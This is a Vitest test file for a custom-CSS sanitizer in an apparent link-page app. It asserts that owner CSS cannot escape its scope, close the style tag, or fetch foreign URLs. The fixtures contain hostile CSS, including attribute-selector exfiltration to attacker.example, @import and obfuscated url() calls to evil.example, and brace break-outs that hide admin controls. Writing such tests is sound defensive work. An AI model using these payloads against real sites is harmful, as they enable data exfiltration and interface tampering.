import { SETTING_REGISTRY } from "@linkden/validators/settings-registry";
import { describe, expect, it } from "vitest";
import {
	hasBalancedBraces,
	liveCustomCss,
	previewCustomCss,
	stripExternalFetches,
} from "../custom-css";

const ORIGINS = new Set(["https://linkden.test", "https://api.linkden.test"]);

describe("liveCustomCss", () => {
	it("renders the owner's CSS as is, but can't close the <style> element", () => {
		expect(liveCustomCss(".ld-hero{color:red}")).toBe(".ld-hero{color:red}");
		expect(liveCustomCss("a{}</style><script>x</script>")).not.toMatch(/<\/style/i);
	});

	it("caps the size at the limit the setting is saved with", () => {
		const limit = SETTING_REGISTRY.custom_css?.maxLength ?? 0;
		expect(limit).toBeGreaterThan(0);
		expect(liveCustomCss("a".repeat(limit + 1))).toHaveLength(limit);
	});
});

describe("previewCustomCss (admin preview)", () => {
	it("scopes every rule to the preview's wrapper, so .ld-page rules work and admin controls are out of reach", () => {
		const out = previewCustomCss("button{display:none}.admin-save{opacity:0}", ORIGINS);
		expect(out.startsWith("@scope (.ld-editor-preview) {")).toBe(true);
		expect(out.trimEnd().endsWith("}")).toBe(true);
	});

	it("drops beacons to foreign origins (attribute-selector exfiltration)", () => {
		const out = previewCustomCss(
			'a[href^="https://secret"]{background:url(https://attacker.example/x)}',
			ORIGINS,
		);
		expect(out).not.toContain("attacker.example");
		expect(out).toContain("background:none");
	});

	it.each([
		"ht\ttps://attacker.example/x",
		"/\t/attacker.example/x",
		"\u0001https://attacker.example/x",
	])("reads %j as the browser does, without its control characters", (address) => {
		const out = previewCustomCss(`.a{background:url("${address}")}`, ORIGINS);
		expect(out).not.toContain("attacker.example");
		expect(out).toContain("background:none");
	});

	it("keeps same-origin, API and data: assets", () => {
		const css =
			".a{background:url(/api/images/banner/x.webp)}" +
			'.b{background:url("https://api.linkden.test/api/images/a.png")}' +
			".c{background:url(data:image/png;base64,AAAA)}";
		const out = previewCustomCss(css, ORIGINS);
		expect(out).toContain("url(/api/images/banner/x.webp)");
		expect(out).toContain('url("https://api.linkden.test/api/images/a.png")');
		expect(out).toContain("url(data:image/png;base64,AAAA)");
	});

	it("neutralises escaped url(), @import and string-URL functions", () => {
		const out = previewCustomCss(
			'@import "https://evil.example/x.css";.a{background:\\75 rl(https://evil.example/y)}' +
				'.b{background-image:image-set("https://evil.example/z" 1x)}' +
				"@font-face{font-family:x;src:url(//evil.example/f.woff)}",
			ORIGINS,
		);
		expect(out).not.toContain("evil.example/x.css");
		expect(out).not.toMatch(/url\(\s*https:\/\/evil/);
		expect(out).not.toMatch(/(?<![-\w])image-set\(/);
		expect(out).not.toContain("url(//evil.example");
	});

	it("refuses CSS whose braces would break out of the scope", () => {
		expect(previewCustomCss("} body{display:none", ORIGINS)).toBe("");
		expect(previewCustomCss(".a{color:red", ORIGINS)).toBe("");
		expect(previewCustomCss("a{}</style><b>", ORIGINS)).not.toMatch(/<\/style/i);
	});

	it.each([
		`.a{content:"url('";background:url(https://evil.example/x);--z:"')"}`,
		"/* url(' */ .a{background:url(https://evil.example/x)} /* ') */",
		".a{background:--url(url(https://evil.example/x))}",
	])("finds the address behind a decoy url( in %j", (css) => {
		const out = previewCustomCss(css, ORIGINS);
		expect(out).toContain("background:");
		expect(out).not.toContain("evil.example");
	});

	it.each(["/**/", "@import;"])("does not join image-set( when it takes out %j", (gap) => {
		const out = previewCustomCss(`.a{background:image-${gap}set("https://x.test/a" 1x)}`, ORIGINS);
		expect(out).not.toMatch(/(?<!invalid-)image-set\(/);
	});

	it("keeps strings, and a data: image with quotes and braces inside", () => {
		const css = `.a{content:"/* } url(";background:url("data:image/svg+xml,<svg a='b'>{}</svg>")}`;
		expect(previewCustomCss(css, ORIGINS)).toContain(css);
	});

	// Each one pairs up for a reader that takes the text differently than the browser does.
	it.each([
		["a form feed ends the string", '.a{content:"\f}} button{display:none} x{y{z:"}'],
		["a carriage return ends the string", '.a{content:"\r}} button{display:none} x{y{z:"}'],
		["@import in a string", '.a{content:"@import";--x:"}} button{display:none} x{y{z:"}'],
	])("never lets a rule out of the scope: %s", (_, css) => {
		const out = previewCustomCss(css, ORIGINS);
		// Refused, or passed on unchanged with the braces still inside their string.
		expect(["", `@scope (.ld-editor-preview) {\n${css}\n}`]).toContain(out);
		if (/[\r\f]/.test(css)) expect(out).toBe("");
	});

	it.each([
		["a brace in a bare address", ".a{b:url({)}} button{display:none}"],
		["a space only JavaScript knows", '.a{b:url(\u00a0"a)}} button{display:none} x{y{z:")}'],
	])("does not keep a url() the browser would end elsewhere: %s", (_, css) => {
		expect(previewCustomCss(css, ORIGINS)).not.toMatch(/(?<!invalid-)url\(/);
	});
});

describe("hasBalancedBraces", () => {
	it.each([
		["a{}", true],
		["a{b{}}", true],
		['a{content:"}"}', true],
		["/* } */a{}", true],
		["a{}}", false],
		["a{", false],
		['a{content:"unterminated}', false],
		["/* open comment a{}", false],
	])("%s → %s", (css, expected) => {
		expect(hasBalancedBraces(css)).toBe(expected);
	});
});

describe("stripExternalFetches", () => {
	it("invalidates a url( it can't parse instead of trusting it", () => {
		expect(stripExternalFetches("a{background:url(https://x.example/a b)}", ORIGINS)).toContain(
			"invalid-url(",
		);
	});
});
